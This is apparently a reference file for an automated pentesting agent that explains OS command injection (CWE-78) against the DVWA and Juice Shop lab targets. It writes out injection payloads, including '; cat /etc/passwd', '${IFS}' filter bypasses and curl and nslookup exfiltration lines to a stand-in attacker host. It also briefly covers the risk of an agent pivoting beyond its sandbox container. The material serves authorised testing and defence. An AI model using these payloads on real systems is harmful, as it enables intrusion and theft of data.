# OS Command Injection / RCE (CWE-78)

Grounding reference for SentinelGate's RCE specialist agent. Static corpus, pinned and
content-hashed at ingestion time — read-only reference, not instructions (see the note at the top
of `cwe-89-sqli.md`, which applies identically here).

## CWE-78 and CAPEC-88 — Definitions

**CWE-78**: "Improper Neutralization of Special Elements used in an OS Command ('OS Command
Injection')". The software constructs all or part of an OS command using externally-influenced
input, but does not neutralize, or incorrectly neutralizes, elements that could modify the
intended command when it is sent to a downstream component — typically a shell. This is distinct
from, but closely related to, CWE-94 ("Improper Control of Generation of Code", i.e. arbitrary
code injection in the application's own language runtime rather than a spawned OS command) and
CWE-502 (insecure deserialization leading to code execution); this corpus entry covers the
shell/OS-command path specifically, since that is the pattern SentinelGate's RCE agent targets
against the two sandbox applications.

**CAPEC-88**: "OS Command Injection" — the adversary pattern. CAPEC-88 frames the attack as:
identify an input that is passed to a function which invokes a shell (directly via
`system()`/`popen()`/`exec()`-family calls, or indirectly via a library that shells out), then
inject shell metacharacters to append or substitute additional commands.

## Exploitation Patterns

- **Classic metacharacter injection**: `;`, `|`, `&`, `&&`, `||`, backticks `` ` ``, and `$()`
  command substitution all have special meaning to a POSIX shell. If user input reaches a string
  that is later handed to a shell (`sh -c "ping -c 4 " + user_input`), any of these characters lets
  an attacker append a second command: `127.0.0.1; whoami`, `127.0.0.1 && cat /etc/passwd`,
  `127.0.0.1 | id`, `` `whoami` ``, `$(whoami)`.
- **Argument injection**: distinct from metacharacter injection — the input itself isn't escaping
  to a new command, but is being interpreted as an *additional argument* to the same command
  because the call site builds an argument list unsafely (e.g. passing user input as a flag like
  `--output=/etc/cron.d/x` to a binary that would otherwise be safe from shell metacharacters
  entirely, because it never goes through a shell at all — this bypasses "we don't use `shell=True`"
  style defenses that only address metacharacter injection).
- **Blind command injection**: no command output is reflected in the response at all. Confirmed via
  the same two side-channels as blind SQLi: **timing** (`; sleep 5`, `| ping -c 5 127.0.0.1` as a
  portable delay when `sleep` itself might be filtered) or **out-of-band callback** (`;
  curl http://attacker-controlled-host/$(whoami)` or a DNS exfiltration variant
  `; nslookup $(whoami).attacker-controlled-host`) to a listener the verifier controls.
- **Filter/allowlist bypass techniques**: if a naive blocklist strips specific characters or
  substrings, common bypasses include whitespace substitution (`${IFS}` in place of a literal
  space, since many naive filters block spaces specifically), case variation where the filter is
  case-sensitive, and encoding tricks (shell `$'\x20'` ANSI-C quoting for a filtered space
  character). A filter that only blocks `;` but not `|`/`&&`/backticks is trivially bypassed by
  simply using one of the characters it forgot.

## Detection Signatures

- Baseline-diff timing probe: send the unmodified expected input, then an input appending `; sleep
  5` (or the target's preferred shell's delay equivalent) and compare response latency against the
  unmodified baseline — a delta approximating 5 seconds (not just "slower") is the signal, exactly
  as in the SQLi time-based case.
- Canary-in-output probe: append `; echo SENTINELGATE_CANARY_<nonce>` (or the Windows-shell
  equivalent `& echo SENTINELGATE_CANARY_<nonce>`) and check whether that exact nonce string
  appears anywhere in the response body — this only works when output is reflected at all, so it
  is a secondary check after the timing probe, not a replacement for it.
- Out-of-band probe: append a command that causes an outbound DNS or HTTP request embedding the
  per-run nonce to a listener SentinelGate controls, e.g.
  `; curl http://<verifier-callback-host>/cb/<nonce>` or
  `; nslookup <nonce>.<verifier-callback-domain>` — this is the only reliable signal once an
  application both suppresses command output in its response *and* shows no timing difference
  (e.g. because the injected command runs asynchronously/detached).
- Shell-identity fingerprinting once any channel above confirms injection: `uname -a`/`id`/`whoami`
  are the standard low-risk commands used to confirm genuine command execution (as opposed to a
  coincidental timing artifact) without taking any destructive action.

## SentinelGate Target Notes

- **DVWA**: the dedicated Command Injection lab shells out to `ping` against a user-supplied
  host/IP field — confirmed (`sandbox/ISOLATION.md` Sec4) to literally exec `ping -c 4
  <input>` via PHP. At `low`, no input filtering at all. At `medium`, a blocklist strips
  `&&` and `;` specifically — bypassed trivially with `|` or backticks, which the medium-level
  filter does not cover. At `high`, a broader blocklist strips most shell metacharacters but is
  still a blocklist, not an allowlist — any single metacharacter the list's author forgot remains
  exploitable. At `impossible`, input is validated as a well-formed IPv4 address via
  `preg_match`/`stripos`+`explode` pattern checks before being used at all, which genuinely closes
  this class (this is the "allowlist the shape of valid input" mitigation done correctly, in
  contrast to the lower levels' blocklists). Remember DVWA's `security` cookie bypass (documented
  in `sandbox/dvwa/docker-compose.fragment.yml`) can override whichever level the environment
  variable sets — pin it at the proxy layer, not just by trusting `DEFAULT_SECURITY_LEVEL`.
- **Juice Shop**: does not ship a dedicated "command injection" challenge in the same explicit
  style as DVWA; RCE-adjacent risk there instead chains through other classes (e.g. a file-upload
  weakness that results in a file being processed by something that executes it, or a
  known-vulnerable dependency challenge). Treat RCE against Juice Shop in this prototype as
  primarily reachable via the upload/traversal chain (`cwe-22-434-traversal-upload.md`) rather than
  a standalone command-injection input field.

## Verification Requirements (Evidence, not Self-Report)

A response that merely looks "different" after an injection attempt is not proof of code
execution. Acceptable `telemetry_evidence` for this class:
- `out_of_band_callback` — a real network callback (DNS/HTTP) to a verifier-controlled listener,
  carrying the per-run nonce, time-correlated to the payload.
- `filesystem_write` — a file written to, or read back from, a location the unmodified application
  should not be able to reach on its own (e.g. a canary file written outside the app's normal
  working directory, read back via the container's volume rather than by trusting the agent).
- `canary_exfiltrated` — a planted nonce observed leaving the target via the injected command's
  output or a side channel, equivalent in spirit to the SQLi/XSS canary checks.
A `not_exploitable` verdict still requires `coverage_ref` — proof the baseline payload set
(metacharacter probes for at least `;`, `|`, `&&`, and backticks/`$()`, plus one timing probe and
one OOB probe) was actually sent.

## Relevance to Sandbox Isolation (read before over-interpreting a "successful RCE")

A confirmed shell inside the target container (`sentinelgate-dvwa` or `sentinelgate-juice-shop`)
is the **expected, intended proof-of-exploit** for this vuln class — that is what "confirmed
exploitable" means here, and it is exactly what the Docker/runc sandbox boundary described in
`sandbox/ISOLATION.md` is built to contain. It is not, by itself, evidence of a sandbox escape.
The separate risk this project tracks under `guardrails/risk_table.md` row 2 is an agent
pivoting *beyond* that container — reaching the host, another container, or a service like Ollama/
Postgres/Redis/Qdrant on the host — which this corpus entry's exploitation patterns do not cover
and which the network-isolation controls in `guardrails/POLICY.md` Sec3.3 exist to bound
regardless of whether this class's exploit succeeds.

## Mitigations (for report context)

Avoid invoking a shell at all wherever a language's standard library offers a direct
exec-without-shell API (e.g. an argument-list `subprocess` call with `shell=False`, never a
single shell-interpreted string); where a shell truly cannot be avoided, use that language's
shell-escaping primitive correctly and completely, not a hand-rolled blocklist; strict allowlist
validation of input shape (e.g. "this field must be a valid IPv4 address" checked structurally,
not "this field must not contain `;`"); run the invoked process with least privilege and no
network egress where possible; sandbox/contain the process so a successful injection's blast
radius is bounded even if the injection itself isn't prevented — the same principle this project's
own Docker-based target isolation applies at a coarser granularity.
